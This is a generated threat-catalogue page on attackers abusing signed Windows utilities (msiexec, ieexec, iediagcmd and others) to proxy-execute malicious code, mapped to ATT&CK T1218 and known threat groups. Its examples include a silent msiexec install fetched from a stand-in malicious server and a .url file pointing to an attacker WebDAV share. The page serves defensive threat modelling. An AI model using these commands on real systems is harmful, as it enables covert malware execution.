[Catalogue](../README.md) / [Threat vectors](README.md)

# Leverage Windows Utilities for Proxy Execution of Malicious Code

*Threat vector · `threat::1.0` · version 1 · modified 2024-11-04 · TLP:CLEAR*

Threat actors frequently exploit legitimate Windows utilities to execute malicious 
code covertly, a technique known as "Living off the Land" (LotL). 
By using trusted system binaries, attackers can bypass security measures that focus 
on untrusted or unusual processes, thereby reducing the likelihood of detection.

### 1. Ieexec.exe

**Description**: A utility that executes .NET programs. Threat actors can use ieexec.exe 
to run malicious executables under the guise of Internet Explorer components.

Example:

```
ieexec.exe C:\path\to\malicious.exe
```

### 2. Ie4uinit.exe

**Description**: Initializes user-specific settings for Internet Explorer. 
Can be misused to execute INF files.

Example:

```
ie4uinit.exe -UserIconConfig
```

### 3. Msiexec.exe

**Description**: Used for installing, modifying, and performing operations 
on Windows Installer packages. Threat actors can execute malicious MSI packages or scripts.

Example:

```
msiexec.exe /q /i http://malicious-server/payload.msi
```

### 4. Pcwrun.exe

**Description**: Part of the Performance Counters for Windows. 
It can be exploited to run scripts or executables under certain conditions.

Example:

```
Pcwrun.exe /../../$(calc).exe
```

### 5. DevToolsLauncher.exe

**Description**: Associated with Visual Studio development tools. 
It can be abused to execute code or scripts in the context of development environments.

Example:

> Execute any binary with given arguments and it will call developertoolssvc.exe. 
developertoolssvc is actually executing the binary.

```
devtoolslauncher.exe LaunchForDeploy [PATH_TO_BIN] "argument here" test
```

### 6. Iediagcmd.exe

**Description**: Diagnostics Utility for Internet Explorer
It can be used to execute binary pre-planted.

Example:

A .url file is sent to the victim or planted on disk.
It sets the WorkingDirectory to \\attacker.webdav.server\share
iediagcmd.exe tries to launch other tools like route.exe, 
netsh.exe, or CustomShellHost.exe.

```
[InternetShortcut]
URL=C:\\Program Files\\Internet Explorer\\iediagcmd.exe
WorkingDirectory=\\\\192.168.8.200@80\\payload
IconFile=C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe
IconIndex=13
ShowCommand=7
```

| Property | Value |
| --- | --- |
| Criticality | Medium |
| Severity | Significant incident |
| Kill chain | Execution |
| Surface | Windows, Windows::Desktop, Azure::Compute::Virtual Machines, Web Servers |
| Actors | [Enterprise] APT29, UNC2452, [Enterprise] FIN7, FIN7, [Enterprise] APT38, Lazarus Group |
| ATT&CK | [`T1218`](https://attack.mitre.org/techniques/T1218) System Binary Proxy Execution |
| Detection coverage | None |

> [!WARNING]
> No detection objective addresses this threat vector yet.

**On this page:** [Assessment](#assessment) · [Surface](#surface) · [Actors](#actors) · [ATT&CK techniques](#attck-techniques) · [Chaining](#chaining) · [References](#references) · [Metadata](#metadata)

## Assessment

**Criticality: Medium**. A Medium priority incident may affect public health or safety, national security, economic security, foreign relations, civil liberties, or public confidence.

**Terrain:** Threat actors must have access to a Windows system with user-level privileges 
where Windows utilities are available.

**Kill chain** (phase 12 of 18, stage Network Propagation): … Discovery → Privilege Escalation → **Execution** → Credential Access → Lateral Movement …

```mermaid
flowchart TB
    accTitle: Kill-chain position
    accDescr: The threat's own phase, and the phases of the threats chained to it.
    subgraph lane1["Initial Foothold"]
        direction LR
        kc1(["Reconnaissance"])
        kc2(["Weaponization"])
        kc3(["Delivery"])
        kc4(["Social Engineering"])
        kc5(["Exploitation"])
        kc6(["Persistence"])
        kc7(["Defense Evasion"])
        kc8(["Command & Control"])
    end
    subgraph lane2["Network Propagation"]
        direction LR
        kc9(["Pivoting"])
        kc10(["Discovery"])
        kc11(["Privilege Escalation"])
        kc12(["Execution<br>this threat"])
        kc13(["Credential Access"])
        kc14(["Lateral Movement"])
    end
    subgraph lane3["Action on Objectives"]
        direction LR
        kc15(["Collection"])
        kc16(["Exfiltration"])
        kc17(["Impact"])
        kc18(["Objectives"])
    end
    kc1 --> kc2
    kc2 --> kc3
    kc3 --> kc4
    kc4 --> kc5
    kc5 --> kc6
    kc6 --> kc7
    kc7 --> kc8
    kc9 --> kc10
    kc10 --> kc11
    kc11 --> kc12
    kc12 --> kc13
    kc13 --> kc14
    kc15 --> kc16
    kc16 --> kc17
    kc17 --> kc18
    lane1 --> lane2 --> lane3
    classDef phase fill:#f9fafb,stroke:#d0d5dd,color:#475467
    classDef focus stroke-width:3px
    class kc1,kc2,kc3,kc4,kc5,kc6,kc7,kc8,kc9,kc10,kc11,kc12,kc13,kc14,kc15,kc16,kc17,kc18 phase
    class kc12 focus
    classDef current fill:#eff8ff,stroke:#1570ef,color:#102a56,stroke-width:3px
    class kc12 current
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane2 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane3 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* stadium = kill-chain phase; bold outline = this page. *Colours:* blue = this threat vector.

| Dimension | Assessment | Description |
| --- | --- | --- |
| Severity | Significant incident | A cyber attack which has a serious impact on a large organisation or on wider / local government, or which poses a considerable risk to central government or (inter)national essential services. |
| Impact | Data Breach<br>Business disruption<br>Reputational Damages | Non-public information has been accessed from the outside, and successfully extracted.<br>Business disruption<br>Damages to the organization public view may be achieved by using directly the access gained, or indirectly with data gathered. |
| Leverage | Elevation of privilege<br>Tampering<br>Information Disclosure | Capacity to augment leverage over the target system by upgrading the compromised access rights<br>Threat action intending to maliciously change or modify persistent data, such as records in a database, and the alteration of data in transit between two computers over an open network, such as the Internet.<br>Threat action intending to read a file that one was not granted access to, or to read data in transit. |
| Viability | Likely | Probable (probably) - 55-80% |
| Kill chain | Execution | Techniques that result in execution of attacker-controlled code on a local or remote system. |

## Surface

| Surface | Description |
| --- | --- |
| Windows | Microsoft Windows operating systems (all versions) |
| Windows::Desktop | Microsoft Windows desktop editions |
| Azure::Compute::Virtual Machines | Azure Virtual Machines |
| Web Servers | HTTP servers and reverse proxies |

## Actors

| Actor | ID | Source | Description |
| --- | --- | --- | --- |
| [[Enterprise] APT29](https://attack.mitre.org/groups/G0016)<br>*also IRON RITUAL, IRON HEMLOCK, NobleBaron, Dark Halo and 10 more* | `att&ck::G0016` | att&ck | [APT29](https://attack.mitre.org/groups/G0016) is threat group that has been attributed to Russia's Foreign Intelligence Service (SVR). |
| UNC2452 | `misp::2ee5ed7a-c4d0-40be-a837-20817474a15b` | misp | Reporting regarding activity related to the SolarWinds supply chain injection has grown quickly since initial disclosure on 13 December 2020. |
| [[Enterprise] FIN7](https://attack.mitre.org/groups/G0046)<br>*also GOLD NIAGARA, ITG14, Carbon Spider, ELBRUS and 1 more* | `att&ck::G0046` | att&ck | [FIN7](https://attack.mitre.org/groups/G0046) is a financially-motivated threat group that has been active since 2013. |
| FIN7 | `misp::00220228-a5a4-4032-a30d-826bb55aa3fb` | misp | Groups targeting financial organizations or people with significant financial assets. |
| [[Enterprise] APT38](https://attack.mitre.org/groups/G0082)<br>*also NICKEL GLADSTONE, BeagleBoyz, Bluenoroff, Stardust Chollima and 2 more* | `att&ck::G0082` | att&ck | [APT38](https://attack.mitre.org/groups/G0082) is a North Korean state-sponsored threat group that specializes in financial cyber operations; it has been attributed to the Reconnaissance General Bureau. |
| Lazarus Group | `misp::68391641-859f-4a9a-9a1e-3e5cf71ec376` | misp | Since 2009, HIDDEN COBRA actors have leveraged their capabilities to target and compromise a range of victims; some intrusions have resulted in the exfiltration of data while others have been disruptive in nature. |

## ATT&CK techniques

| Technique | Name | Tactics | Detected by | Summary |
| --- | --- | --- | --- | --- |
| [`T1218`](https://attack.mitre.org/techniques/T1218) | System Binary Proxy Execution | Stealth | *No rule* | Adversaries may bypass process and/or signature-based defenses by proxying execution of malicious content with signed, or otherwise trusted, binaries. |

## Chaining

```mermaid
flowchart LR
    accTitle: Threat chaining of Leverage Windows Utilities for Proxy Execution of Malicious Code
    accDescr: Threat vectors linked by chaining relations, grouped by kill-chain phase.
    subgraph lane1["Execution"]
        thr1{{"Leverage Windows Utilities<br>for Proxy Execution of<br>Malicious Code"}}
        thr2{{"Abuse of Windows Utilities"}}
    end
    thr2 ==>|"implemented"| thr1
    classDef threat fill:#fdecea,stroke:#b42318,color:#3d0c09
    classDef focus stroke-width:3px
    class thr1,thr2 threat
    class thr1 focus
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* hexagon = threat vector; bold outline = this page. *Lines:* thick line = composition.

### Chaining relations

| Relation | Threat vector | Family | Meaning |
| --- | --- | --- | --- |
| `implements` | [Abuse of Windows Utilities](abuse-of-windows-utilities.md) | atomicity | This TVM is implementing the bigger TVM : Abuse of Windows Utilities |

## References

| Kind | Key | Reference |
| --- | --- | --- |
| Public | 1 | [https://lolbas-project.github.io/](https://lolbas-project.github.io/) |
| Public | 2 | [https://www.whitecloudsecurity.com/news/2025/June/Stealth-Falcon-Living-off-the-Land-Attack-Zero-Day/](https://www.whitecloudsecurity.com/news/2025/June/Stealth-Falcon-Living-off-the-Land-Attack-Zero-Day/) |

## Metadata

| Field | Value |
| --- | --- |
| UUID | `426a0ab5-66e7-4149-82b0-6357a1cf4b4b` |
| Schema | `threat::1.0` |
| Version | `1` |
| Created | `2024-11-04` |
| Modified | `2024-11-04` |
| TLP | clear (`TLP:CLEAR`) |
| Organisation | EC DIGIT CSOC (`56b0a0f0-b0bc-47d9-bb46-02f80ae2065a`) |

<!-- Generated by opentide (opentide generate docs). Edit the object's YAML instead: this page is rewritten on every run. -->
